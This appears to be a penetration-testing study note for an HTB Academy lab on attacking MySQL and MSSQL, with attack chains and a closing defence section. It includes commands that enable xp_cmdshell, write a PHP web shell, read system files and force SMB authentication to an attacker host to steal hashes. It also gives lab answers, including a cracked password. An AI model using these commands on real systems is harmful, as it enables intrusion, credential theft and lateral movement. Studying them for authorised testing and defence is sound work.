---
tags:
  - cpts
  - common-services
  - sql
  - mssql
  - mysql
  - lateral-movement
date: "2026-08-14"
status: complete
difficulty: advanced
---
---
tags:
  - cpts
  - common-services
  - sql
  - mssql
  - mysql
  - lateral-movement
date: "2026-08-14"
status: complete
difficulty: advanced
---

# 🗄️ SQL Database Attacks (MySQL & MSSQL)

> [!ABSTRACT] Overview
> This document covers **exploitation techniques** against SQL databases (MySQL and MSSQL), focusing on practical attack methodologies from HTB Academy's "Attacking Common Services" module. Database attacks can lead to **data extraction, command execution, privilege escalation, and lateral movement**.
> 
> > *"Database hosts are considered to be high targets since they are responsible for storing all kinds of sensitive data, including user credentials, PII, business-related data, and payment information. These services often are configured with highly privileged users."*

---

## 🏗️ SQL Attack Methodology

> [!INFO] Attack Chain & Key Vectors
> **Attack Chain Overview:**
> ```text
> Service Discovery → Authentication Bypass → Database Enumeration → Data Extraction → Command Execution → Lateral Movement
> ```
> 
> **Key Attack Vectors:**
> - **Authentication Bypass:** Default credentials, timing attacks, weak passwords.
> - **Database Enumeration:** Tables, schemas, sensitive data extraction.
> - **Command Execution:** `xp_cmdshell` (MSSQL), UDF functions (MySQL).
> - **File Operations:** Read/write local files to drop web shells or read credentials.
> - **Hash Stealing:** SMB integration attacks to capture service account hashes.
> - **Privilege Escalation:** User impersonation (`EXECUTE AS LOGIN`).
> - **Lateral Movement:** Abusing Linked Servers to pivot to other SQL instances.

---

## 📍 Service Discovery & Analysis

> [!EXAMPLE] Default Ports & Nmap Scanning
> ```bash
> # MSSQL default ports: TCP/1433 (default), UDP/1434 (SQL Browser), TCP/2433 (hidden)
> # MySQL default port: TCP/3306
> 
> # Comprehensive Nmap scan
> nmap -Pn -sV -sC -p1433,3306 10.10.10.125
> ```

> [!CHECK] Key Information to Extract
> - **Database Version:** For vulnerability research (e.g., CVE mapping).
> - **Authentication Mode:** Windows Auth vs. Mixed Mode (MSSQL).
> - **Domain Information:** Extracted via NTLM-info scripts (useful for PtH/Relay).
> - **Service Account:** Identifies the context in which the DB engine is running.

---

## 🔐 Authentication Mechanisms & Connections

> [!INFO] MSSQL vs. MySQL Authentication
> **MSSQL Authentication Types:**
> - **Windows Authentication:** Integrated with Active Directory. Domain users can authenticate seamlessly.
> - **Mixed Mode:** Supports both Windows/AD accounts and native SQL Server accounts (e.g., `sa`). Higher attack surface.
> 
> **MySQL Authentication:**
> - Primarily username/password. Can support Windows auth via plugins or socket-based auth on Linux.
> - *Historical Note:* CVE-2012-2122 allowed authentication bypass in MySQL 5.6.x via a timing/heap overflow bug by repeatedly sending incorrect passwords.

> [!EXAMPLE] Database Connection Methods
> **MySQL:**
> ```bash
> mysql -u julio -pPassword123 -h 10.129.20.13
> ```
> 
> **MSSQL (Linux/Impacket):**
> ```bash
> # Impacket mssqlclient (Highly recommended for CPTS)
> mssqlclient.py -p 1433 julio@10.129.203.7
> 
> # Windows Auth via Impacket
> mssqlclient.py -windows-auth DOMAIN/julio@10.129.203.7
> ```
> 
> **MSSQL (Native Tools):**
> ```bash
> # Windows sqlcmd
> sqlcmd -S SRVMSSQL -U julio -P 'MyPassword!' -y 30 -Y 30
> 
> # Linux sqsh alternative
> sqsh -S 10.129.203.7 -U DOMAIN\\julio -P 'MyPassword!' -h
> ```

---

## 🗄️ Database Enumeration & Data Extraction

> [!CHECK] Default System Databases
> | **MySQL** | **MSSQL** | **Purpose** |
> |---|---|---|
> | `mysql` | `master` | System configuration, user accounts, instance info. |
> | `information_schema` | `msdb` | Metadata, SQL Server Agent jobs/backups. |
> | `performance_schema` | `model` | Execution monitoring, template for new DBs. |
> | `sys` | `tempdb` | Performance interpretation, temporary objects. |

> [!EXAMPLE] Essential Enumeration Queries
> ```sql
> -- Show Databases
> SHOW DATABASES;                              -- MySQL
> SELECT name FROM master.dbo.sysdatabases;    -- MSSQL
> 
> -- Select Database
> USE htbusers;                                -- MySQL
> USE htbusers; GO                             -- MSSQL
> 
> -- Show Tables
> SHOW TABLES;                                 -- MySQL
> SELECT table_name FROM htbusers.INFORMATION_SCHEMA.TABLES; -- MSSQL
> 
> -- Extract Data
> SELECT * FROM users;
> ```

---

## 💻 Command Execution & File Operations

### 1. Command Execution (RCE)

> [!ATTENTION] MSSQL: xp_cmdshell
> `xp_cmdshell` allows the execution of OS-level commands. It is disabled by default but can be enabled if the user has `sysadmin` privileges.
> ```sql
> -- Enable advanced options and xp_cmdshell
> EXECUTE sp_configure 'show advanced options', 1; RECONFIGURE;
> EXECUTE sp_configure 'xp_cmdshell', 1; RECONFIGURE;
> 
> -- Execute system command
> EXEC xp_cmdshell 'whoami';
> ```

> [!ATTENTION] MySQL: User Defined Functions (UDF)
> MySQL requires compiling and loading a custom C/C++ shared library (e.g., `lib_mysqludf_sys`) to execute commands.
> ```sql
> SELECT sys_exec('whoami');
> ```

### 2. File Operations (Read/Write)

> [!EXAMPLE] MySQL File Operations
> ```sql
> -- Check if file write is allowed (Empty = Allowed)
> SHOW VARIABLES LIKE "secure_file_priv";
> 
> -- Write web shell to web directory
> SELECT "<?php echo shell_exec($_GET['c']);?>" INTO OUTFILE '/var/www/html/webshell.php';
> 
> -- Read local files
> SELECT LOAD_FILE("/etc/passwd");
> ```

> [!EXAMPLE] MSSQL File Operations
> ```sql
> -- Read system files using OPENROWSET
> SELECT * FROM OPENROWSET(BULK N'C:/Windows/System32/drivers/etc/hosts', SINGLE_CLOB) AS Contents;
> 
> -- Write files using Ole Automation Procedures (Requires sysadmin)
> sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;
> -- (Followed by sp_OACreate and sp_OAMethod to write the file)
> ```

---

## 🕷️ Hash Stealing & Privilege Escalation

### 1. Forced Authentication (Hash Stealing)

> [!ATTENTION] MSSQL SMB Relay/Capture
> If the SQL Server service account has network access, we can force it to authenticate to our rogue SMB server to capture its NetNTLMv2 hash.
> ```sql
> -- Force SMB authentication to attacker using xp_dirtree or xp_subdirs
> EXEC master..xp_dirtree '\\10.10.14.138\share\';
> ```
> *Capture the hash using `sudo responder -I tun0` or `sudo impacket-smbserver share ./ -smb2support`.*

### 2. User Impersonation (Privilege Escalation)

> [!EXAMPLE] MSSQL Impersonation
> If a user has the `IMPERSONATE` permission, they can execute queries as another user (e.g., `sa`).
> ```sql
> -- Find users we can impersonate
> SELECT distinct b.name FROM sys.server_permissions a
> INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
> WHERE a.permission_name = 'IMPERSONATE';
> 
> -- Impersonate the 'sa' account
> EXECUTE AS LOGIN = 'sa';
> SELECT SYSTEM_USER; -- Returns 'sa'
> SELECT IS_SRVROLEMEMBER('sysadmin'); -- Returns 1
> 
> -- Revert to original user
> REVERT;
> ```

---

## 🌐 Lateral Movement: Linked Servers

> [!INFO] Abusing Linked Servers
> MSSQL allows linking to other SQL instances. If the linked server is configured to accept connections from the current server, and the mapped user has `sysadmin` rights on the remote server, we can execute commands remotely.

> [!EXAMPLE] Linked Server Enumeration & Exploitation
> ```sql
> -- Identify linked servers (isremote: 1 = remote, 0 = linked)
> SELECT srvname, isremote FROM sysservers;
> 
> -- Check privileges on the linked server
> EXECUTE('select @@servername, system_user, is_srvrolemember(''sysadmin'')') AT [10.0.0.12\SQLEXPRESS];
> 
> -- Enable xp_cmdshell on the linked server
> EXECUTE('sp_configure ''xp_cmdshell'', 1; RECONFIGURE;') AT [10.0.0.12\SQLEXPRESS];
> 
> -- Execute command on the linked server
> EXECUTE('xp_cmdshell ''whoami''') AT [10.0.0.12\SQLEXPRESS];
> ```

---

## 🎯 HTB Academy Lab Scenarios

> [!SUCCESS] Scenario 1: MSSQL Service Hash Capture
> **Task:** Find the password for the `mssqlsvc` user via hash stealing.
> 
> **Step 1: Start Impacket SMB Server**
> ```bash
> sudo impacket-smbserver share ./ -smb2support
> ```
> 
> **Step 2: Force Authentication via SQL**
> ```sql
> sqlcmd -S 10.129.203.12 -U htbdbuser
> 1> EXEC master..xp_dirtree '\\10.10.14.138\share'
> 2> GO
> ```
> **Step 3: Crack the captured NTLMv2 hash.**
> **✅ Answer:** `princess1`

> [!SUCCESS] Scenario 2: Flag Enumeration with Escalated Privileges
> **Task:** Enumerate the `flagDB` database and extract the flag using the cracked `mssqlsvc` credentials.
> 
> **Step 1: Connect as mssqlsvc**
> ```bash
> sqlcmd -S 10.129.203.12 -U .\\mssqlsvc
> Password: princess1
> ```
> 
> **Step 2: Extract Flag**
> ```sql
> 1> USE flagDB
> 2> GO
> 1> SELECT table_name FROM flagDB.INFORMATION_SCHEMA.tables
> 2> GO
> -- Result: tb_flag
> 
> 1> SELECT * FROM tb_flag
> 2> GO
> -- Result: HTB{...}
> ```
> **✅ Answer:** `HTB{...}`

---

## 📋 Attack Checklist & Defense

> [!TODO] SQL Attack Checklist
> **Authentication & Access:**
> - [ ] Test default/weak credentials (`sa`, `root`, `admin`).
> - [ ] Check for Windows Authentication abuse.
> 
> **Exploitation:**
> - [ ] Enumerate system databases and extract sensitive data.
> - [ ] Test for Command Execution (`xp_cmdshell`, UDFs).
> - [ ] Test File Operations (`LOAD_FILE`, `INTO OUTFILE`, `OPENROWSET`).
> 
> **Post-Exploitation:**
> - [ ] Capture Service Account Hash (`xp_dirtree`).
> - [ ] Check for Impersonation privileges (`EXECUTE AS LOGIN`).
> - [ ] Enumerate and abuse Linked Servers for lateral movement.

> [!CHECK] Defense & Detection Strategies
> **Security Hardening:**
> - **Disable dangerous features:** `xp_cmdshell`, `Ole Automation`, `xp_dirtree` unless strictly required.
> - **Least Privilege:** Never run the SQL service as `SYSTEM` or `Domain Admin`. Use dedicated, low-privilege service accounts.
> - **Network Segmentation:** Database servers should not have direct internet access or unrestricted SMB access to prevent hash relaying.
> 
> **Detection:**
> - Alert on `sp_configure` changes (enabling advanced options).
> - Monitor for `xp_cmdshell` execution and unusual child processes spawned by `sqlservr.exe` or `mysqld.exe`.
> - Track outbound SMB connections (Port 445) originating from database servers.

---

## 🔑 Key Takeaways

> [!TLDR] Summary
> - **High-Value Targets:** Databases hold the keys to the kingdom (PII, credentials, business logic).
> - **RCE is Possible:** Both MSSQL (`xp_cmdshell`) and MySQL (UDFs) can lead to OS-level command execution if misconfigured.
> - **Hash Stealing:** MSSQL's `xp_dirtree` is a classic and highly effective way to capture the service account's NetNTLMv2 hash for offline cracking or relaying.
> - **Impersonation & Linked Servers:** These are the primary vectors for **Privilege Escalation** and **Lateral Movement** within enterprise SQL environments. Always check `sys.server_permissions` and `sysservers`.
> - **Defense:** Strict adherence to the principle of least privilege and disabling unused stored procedures are the best defenses against SQL server compromise.